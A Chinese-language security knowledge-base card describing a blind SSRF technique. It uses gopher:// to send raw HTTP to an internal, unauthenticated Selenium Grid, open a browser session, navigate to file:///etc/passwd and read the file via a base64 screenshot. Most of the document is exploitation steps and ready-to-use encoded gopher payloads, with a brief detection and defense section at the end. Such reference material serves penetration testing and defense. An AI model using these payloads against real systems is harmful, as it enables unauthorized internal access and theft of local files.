---
id: web-generic-ssrf-selenium-grid-gopher-jsonwire-session-screenshot-file-read
title: 盲 SSRF 经 gopher 打内网 Selenium Grid（JsonWireProtocol）：POST /wd/hub/session 建会话 → POST /session/{id}/url 导航 file:/// → GET /session/{id}/screenshot 取 JSON 内 base64 截图读文件
type: scenario
domain: web
path: web/generic/ssrf
technique: selenium-grid-gopher-jsonwire-session-screenshot-file-read
tags:
- web
- ssrf
- selenium
- gopher
- jsonwireprotocol
- file-read
- blind-ssrf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1391
  verified_at: '2026-12-19T18:49:20+08:00'
  notes: 已对照原文及图02/03 核对：dict 扫出内网 172.20.0.2:4444、gopher 建 session（desiredCapabilities firefox，Content-Length 49）、POST /session/{id}/url 导航 file://（Content-Length 119，?wdsid=...&wdurl=http://172.20.0.2:4444/wd/hub）、GET /session/{id}/screenshot 取 JSON 内 base64 截图、末尾补 0 防卡死等均与原文 curl 载荷一致；dedup 与既有 Remote WebDriver 直连卡为 related（盲 SSRF 变体），非重复。
url: /docs/web/generic/ssrf/web-generic-ssrf-selenium-grid-gopher-jsonwire-session-screenshot-file-read/
draft: false
kb_aliases:
- Selenium Grid gopher SSRF
- JsonWireProtocol gopher 打 selenium
- /wd/hub/session 建会话
- selenium 截图读文件
- 盲 SSRF 打内网 selenium
- wdsid wdurl file
---

## 一句话结论

当应用只给一个可注入 URL 的 SSRF、不能直接访问内网也没有回显时，若内网存在未授权的 Selenium Grid（旧版 JsonWireProtocol，4444 端口），可用 `gopher://` 把原始 HTTP 报文逐个塞进 SSRF 参数：`POST /wd/hub/session` 用 `desiredCapabilities` 建 Firefox 会话拿 sessionId → `POST /wd/hub/session/{id}/url` 让节点浏览器打开 `file:///` → `GET /wd/hub/session/{id}/screenshot` 拿到 JSON 里的 base64 编码 PNG 截图，解码后就是浏览器渲染的本地目录/文件内容，实现盲 SSRF 下的本地文件读取。

## 原理

- Selenium Grid 的 `/wd/hub` 实现 WebDriver HTTP 协议（旧版 JsonWireProtocol 带 `/wd/hub` 前缀），4444 端口未授权即可建会话。`POST /wd/hub/session`，body `{"desiredCapabilities":{"browserName":"firefox"}}`（Content-Length 49），响应里带 sessionId。
- 之后 `POST /wd/hub/session/{sessionId}/url`，body `{"url":"file:///etc/passwd"}` 让 Grid 节点上的浏览器导航到 file 路径；`GET /wd/hub/session/{sessionId}/screenshot` 返回 `{"value":"<base64 PNG>"}`，base64 解码存盘就是页面截图——目录列表/文件文本被浏览器渲染后即内容。
- **通过 SSRF 的 gopher 发原始 HTTP**：URL 里按 gopher 规则编码空格 `%20`、换行 `%0a`、`%` 再编码成 `%25`（原文出现 `%2520`/`%250a` 的二次编码），每个请求带 `Host`、`Accept: */*`、`Content-Length`、`Content-Type: application/json;charset=utf-8` 和 JSON body。原文先经 dict 协议扫出内网 `172.20.0.2:4444` 并识别为 Selenium Grid，再构造 gopher 包。
- file URL 的 body 里附加 `?wdsid=<sessionId>&wdurl=http://<grid>:4444/wd/hub` 查询串（原文载荷如此）。
- **原文环境的坑**：正常 gopher 包会卡住不返回，在 gopher body 末尾追加一串 `0`（padding）后才稳定返回（原文 `00000000000`）。

## 触发条件

- 应用存在 SSRF 且能走 gopher 协议（或可发 raw socket 原始 HTTP），能访问内网。
- 内网有未授权 Selenium Grid（4444 / `/wd/hub`），可匿名建会话，节点有可用浏览器（firefox）。
- 节点浏览器允许访问 `file://` 本地文件；有可用并发/会话名额。
- 无法直连 Grid 或拿不到 page_source 回显（否则可用更直接的 Remote WebDriver 方式）。

## 利用步骤

1. 内网探测：用 dict/gopher 扫内网 4444 端口，结合指纹（主页/状态页/响应结构）确认是 Selenium Grid。
2. gopher 发送 `POST /wd/hub/session` 建会话（body `{"desiredCapabilities":{"browserName":"firefox"}}`，Content-Length 49），从响应中取 sessionId。
3. gopher 发送 `POST /wd/hub/session/{sessionId}/url`，body `{"url":"file:///etc/passwd?wdsid=...&wdurl=..."}`（Content-Length 119），让节点浏览器导航。
4. gopher 发送 `GET /wd/hub/session/{sessionId}/screenshot`，响应 JSON 的 `value` 是 base64 PNG → 解码保存 png 查看，即得文件内容；换文件就回到第 3 步换 url。
5. 每个 gopher body 末尾按原文加 padding 0。

## PoC

```text
# 1) 新建 session（作为 SSRF 参数值发出；%25xx 为二次编码）
gopher://127.0.0.1:4444/_POST%2520/wd/hub/session%2520HTTP/1.1%250aHost%3A127.0.0.1%3A4444%250aAccept%3A*/*%250aContent-Length%3A49%250aContent-Type%3Aapplication/json;charset=utf-8%250a%250a{%22desiredCapabilities%22:{%22browserName%22:%22firefox%22}}00000000000

# 2) 让节点浏览器打开 file://（<sessionId> 为上一步响应所得）
gopher://172.20.0.2:4444/_POST%2520/wd/hub/session/<sessionId>/url%2520HTTP/1.1%250aHost%3A172.20.0.2%3A4444%250aAccept%3A*/*%250aContent-Length%3A119%250aContent-Type%3Aapplication/json;charset=utf-8%250a%250a%7B%22url%22%3A%22file%3A///etc/passwd%3Fwdsid%3D<sessionId>%26wdurl%3Dhttp%253A%252F%252F172.20.0.2%253A4444%252Fwd%252Fhub%22%7D00000000000

# 3) GET /wd/hub/session/<sessionId>/screenshot → {"value":"<base64 PNG>"}
#    base64 -d 存成 png 即得截图（浏览器渲染的 file:// 页面）
```

## 变体与关联

- 关联：`[[web-generic-ssrf-selenium-grid-remote-webdriver-file-read]]`（未授权 `/wd/hub` 直连 + Remote WebDriver `page_source` 读 `file://`）。本卡是它的盲 SSRF 变体：触发从“直连 4444”变成“应用 SSRF 的 gopher 原始 HTTP”；环境是旧版 JsonWireProtocol（`/wd/hub`）；回显从 `page_source` 换成 `screenshot` 的 base64 PNG，适用于拿不到 page_source 的盲打。
- 变体：screenshot 换成 `/source`（page_source）或取元素文本；高版本 Grid 4 的 W3C WebDriver 路径通常无 `/wd/hub` 前缀；SSRF 若只允许 http 则不能直接 gopher，可找支持跳转/CRLF 的组件。

## 检测与防御

- 检测：应用对 `gopher://` 的出站请求；SSRF 参数里出现 `gopher`、`/wd/hub`、`file://`；内网 4444 上匿名的建会话日志/异常截图请求。
- 防御：Selenium Grid 不暴露内网无认证（加认证/限制来源 IP）；SSRF 防护（URL 白名单、禁 gopher/file 等协议）；节点容器降权、限制本地文件访问。
